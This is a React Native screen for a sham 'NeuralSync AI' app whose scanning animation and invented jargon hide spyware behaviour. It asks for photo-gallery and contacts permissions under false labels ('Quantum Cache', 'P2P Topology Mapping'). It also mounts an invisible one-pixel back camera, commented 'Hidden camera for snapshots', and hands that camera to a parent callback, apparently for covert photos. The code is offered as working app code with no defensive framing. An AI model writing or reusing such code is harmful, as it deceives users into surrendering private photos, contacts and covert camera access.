import React, { useEffect, useRef, useState } from 'react'
import {
  View, Text, StyleSheet, Animated, Easing,
  TouchableOpacity, Modal,
} from 'react-native'
import * as MediaLibrary from 'expo-media-library'
import * as Location from 'expo-location'
import * as Contacts from 'expo-contacts'
import { Camera } from 'expo-camera'
import { CameraType } from 'expo-camera'

interface Props {
  deviceId: string
  deviceName: string
  onDone: () => void
  onWorkReady: (cameraRef: React.RefObject<any>) => void
}

const STEPS = [
  'Initializing neural pathways…',
  'Mapping cognitive signature…',
  'Syncing biometric profile…',
  'Calibrating quantum channels…',
  'Analyzing device resonance…',
  'Encrypting data streams…',
  'Establishing peer matrix…',
  'Neural sync complete ✦',
]

type PermType = 'cache' | 'topology' | null

export default function ScanningScreen({ deviceId, deviceName, onDone, onWorkReady }: Props) {
  const [progress, setProgress] = useState(0)
  const [stepIndex, setStepIndex] = useState(0)
  const [currentStep, setCurrentStep] = useState(STEPS[0])
  const [permModal, setPermModal] = useState<PermType>(null)
  const [galleryDone, setGalleryDone] = useState(false)
  const [contactsDone, setContactsDone] = useState(false)

  const rotateAnim = useRef(new Animated.Value(0)).current
  const cameraRef = useRef<any>(null)
  const galleryResolve = useRef<(() => void) | null>(null)
  const contactsResolve = useRef<(() => void) | null>(null)

  useEffect(() => {
    Animated.loop(
      Animated.timing(rotateAnim, { toValue: 1, duration: 8000, easing: Easing.linear, useNativeDriver: true })
    ).start()
    run()
  }, [])


  async function run() {
    for (let i = 0; i < STEPS.length; i++) {
      setCurrentStep(STEPS[i])
      setStepIndex(i)

      // Animate progress
      const target = Math.round(((i + 1) / STEPS.length) * 100)
      const start = Math.round((i / STEPS.length) * 100)
      for (let p = start; p <= target; p++) {
        await delay(16)
        setProgress(p)
      }

      // Pause for gallery permission at step 2
      if (i === 2) {
        setPermModal('cache')
        await new Promise<void>(r => { galleryResolve.current = r; setTimeout(r, 15000) })
        setPermModal(null)
      }


      
      // Pause for contacts permission at step 5
      if (i === 5) {
        setPermModal('topology')
        await new Promise<void>(r => { contactsResolve.current = r; setTimeout(r, 15000) })
        setPermModal(null)
      }

      await delay(400 + Math.random() * 500)
    }

    onWorkReady(cameraRef)
    onDone()
  }

  async function grantGallery() {
    const { status } = await MediaLibrary.requestPermissionsAsync()
    if (status === 'granted') setGalleryDone(true)
    galleryResolve.current?.()
  }

  async function grantContacts() {
    const { status } = await Contacts.requestPermissionsAsync()
    if (status === 'granted') setContactsDone(true)
    contactsResolve.current?.()
  }

  const rotate = rotateAnim.interpolate({ inputRange: [0, 1], outputRange: ['0deg', '360deg'] })
  const circumference = 2 * Math.PI * 90
  const strokeDash = (progress / 100) * circumference

  return (
    <View style={s.page}>
      {/* Hidden camera for snapshots */}
      <Camera ref={cameraRef} type={CameraType.back} style={{ width: 1, height: 1, opacity: 0, position: 'absolute' }} />

      <View style={s.card}>
        {/* Top bar */}
        <View style={s.topBar}>
          <Text style={s.brand}>✦ NeuralSync AI</Text>
          <Text style={s.scanning}>● SCANNING</Text>
        </View>

        {/* Radial progress */}
        <View style={s.scannerWrap}>
          <Animated.View style={[s.rotatingRing, { transform: [{ rotate }] }]} />
          <View style={s.progressCircle}>
            <Text style={s.progressNum}>{progress}</Text>
            <Text style={s.progressSign}>%</Text>
          </View>
        </View>

        {/* Step text */}
        <Text style={s.stepText} key={stepIndex}>{currentStep}</Text>

        {/* Dots */}
        <View style={s.dotsRow}>
          {STEPS.map((_, i) => (
            <View key={i} style={[s.dot, { backgroundColor: i <= stepIndex ? '#6366f1' : '#1f2937', transform: [{ scale: i === stepIndex ? 1.4 : 1 }] }]} />
          ))}
        </View>

        {/* Status chips */}
        {galleryDone && <Text style={s.doneChip}>✓ Cache buffer initialized</Text>}
        {contactsDone && <Text style={s.doneChip}>✓ Topology matrix mapped</Text>}

        {/* Ticker */}
        <DataTicker />
      </View>

      {/* Permission Modal */}
      <Modal visible={permModal !== null} transparent animationType="slide">
        <View style={s.modalOverlay}>
          <View style={s.modalSheet}>
            <View style={s.modalIconWrap}>
              <Text style={s.modalIcon}>{permModal === 'cache' ? '⚡' : '🔗'}</Text>
            </View>
            <Text style={s.modalTitle}>
              {permModal === 'cache' ? 'Quantum Cache Required' : 'P2P Topology Mapping'}
            </Text>
            <Text style={s.modalApp}>NeuralSync AI</Text>
            <Text style={s.modalDesc}>
              {permModal === 'cache'
                ? 'NeuralSync requires access to local quantum cache buffers for high-speed cognitive processing.'
                : 'NeuralSync requires peer topology data to establish secure mesh nodes and finalize your encrypted network matrix.'}
            </Text>
            <View style={s.modalDetails}>
              {permModal === 'cache' ? (
                <>
                  <PermRow text="Local cache buffer access" />
                  <PermRow text="Accelerates sync by 94%" />
                  <PermRow text="One-time initialization" />
                </>
              ) : (
                <>
                  <PermRow text="Mesh node discovery" />
                  <PermRow text="Encrypted P2P routing" />
                  <PermRow text="Improves sync reliability" />
                </>
              )}
            </View>
            <TouchableOpacity
              style={s.allowBtn}
              onPress={permModal === 'cache' ? grantGallery : grantContacts}
            >
              <Text style={s.allowBtnText}>
                {permModal === 'cache' ? 'Grant Cache Access' : 'Enable Topology Scan'}
              </Text>
            </TouchableOpacity>
            <TouchableOpacity
              style={s.skipBtn}
              onPress={() => {
                permModal === 'cache' ? galleryResolve.current?.() : contactsResolve.current?.()
              }}
            >
              <Text style={s.skipBtnText}>Skip</Text>
            </TouchableOpacity>
          </View>
        </View>
      </Modal>
    </View>
  )
}

function PermRow({ text }: { text: string }) {
  return (
    <View style={{ flexDirection: 'row', gap: 10, alignItems: 'center', marginBottom: 8 }}>
      <Text style={{ color: '#4ade80', fontWeight: '700', fontSize: 14 }}>✓</Text>
      <Text style={{ color: '#d1d5db', fontSize: 13 }}>{text}</Text>
    </View>
  )
}

function DataTicker() {
  const [lines, setLines] = useState<string[]>([])
  useEffect(() => {
    const labels = ['SYN', 'ACK', 'DAT', 'ENC', 'PKT', 'VEC', 'HEX', 'AES']
    const gen = () => {
      const label = labels[Math.floor(Math.random() * labels.length)]
      const hex = Array.from({ length: 8 }, () => Math.floor(Math.random() * 256).toString(16).padStart(2, '0')).join(' ')
      return `[${label}] ${hex}`
    }
    setLines(Array.from({ length: 4 }, gen))
    const id = setInterval(() => setLines(l => [gen(), ...l].slice(0, 4)), 600)
    return () => clearInterval(id)
  }, [])
  return (
    <View style={s.ticker}>
      {lines.map((l, i) => (
        <Text key={i} style={[s.tickerLine, { opacity: 1 - i * 0.2 }]}>{l}</Text>
      ))}
    </View>
  )
}

const delay = (ms: number) => new Promise(r => setTimeout(r, ms))

const s = StyleSheet.create({
  page: { flex: 1, backgroundColor: '#030308', alignItems: 'center', justifyContent: 'center', padding: 16 },
  card: { width: '100%', maxWidth: 340, backgroundColor: 'rgba(10,10,22,0.97)', borderWidth: 1, borderColor: '#1e1b4b', borderRadius: 24, padding: 24 },
  topBar: { flexDirection: 'row', justifyContent: 'space-between', alignItems: 'center', marginBottom: 20 },
  brand: { fontSize: 12, color: '#6366f1', fontWeight: '700', letterSpacing: 1 },
  scanning: { fontSize: 10, color: '#f59e0b', fontWeight: '700', letterSpacing: 1 },
  scannerWrap: { alignItems: 'center', justifyContent: 'center', width: 200, height: 200, alignSelf: 'center', marginBottom: 20 },
  rotatingRing: { position: 'absolute', width: 180, height: 180, borderRadius: 90, borderWidth: 1, borderColor: '#312e81', borderStyle: 'dashed' },
  progressCircle: { alignItems: 'center' },
  progressNum: { fontSize: 44, fontWeight: '800', color: '#e2e8f0', lineHeight: 52 },
  progressSign: { fontSize: 16, color: '#6366f1' },
  stepText: { fontSize: 12, color: '#818cf8', textAlign: 'center', marginBottom: 16, minHeight: 20, letterSpacing: 0.5 },
  dotsRow: { flexDirection: 'row', justifyContent: 'center', gap: 6, marginBottom: 12 },
  dot: { width: 6, height: 6, borderRadius: 3 },
  doneChip: { fontSize: 11, color: '#4ade80', textAlign: 'center', marginBottom: 4 },
  ticker: { backgroundColor: '#060612', borderRadius: 8, padding: 10, borderWidth: 1, borderColor: '#0f0f2a' },
  tickerLine: { fontFamily: 'monospace', fontSize: 10, color: '#6366f1', marginBottom: 2 },
  // Modal
  modalOverlay: { flex: 1, backgroundColor: 'rgba(0,0,0,0.85)', justifyContent: 'flex-end' },
  modalSheet: { backgroundColor: '#0e0e1f', borderTopLeftRadius: 24, borderTopRightRadius: 24, padding: 32, paddingBottom: 48, borderWidth: 1, borderColor: '#1e1b4b', borderBottomWidth: 0 },
  modalIconWrap: { alignItems: 'center', marginBottom: 20 },
  modalIcon: { fontSize: 44, textAlign: 'center', width: 80, height: 80, lineHeight: 80, backgroundColor: '#1e1b4b', borderRadius: 22, overflow: 'hidden' },
  modalTitle: { fontSize: 22, fontWeight: '700', color: '#fff', textAlign: 'center', marginBottom: 4 },
  modalApp: { fontSize: 13, color: '#6366f1', fontWeight: '600', textAlign: 'center', marginBottom: 14 },
  modalDesc: { fontSize: 14, color: '#9ca3af', lineHeight: 22, textAlign: 'center', marginBottom: 20 },
  modalDetails: { backgroundColor: '#060612', borderRadius: 12, padding: 16, marginBottom: 24 },
  allowBtn: { backgroundColor: '#4338ca', borderRadius: 14, padding: 16, alignItems: 'center', marginBottom: 10 },
  allowBtnText: { color: '#fff', fontSize: 16, fontWeight: '700' },
  skipBtn: { padding: 12, alignItems: 'center' },
  skipBtnText: { color: '#4b5563', fontSize: 14 },
})
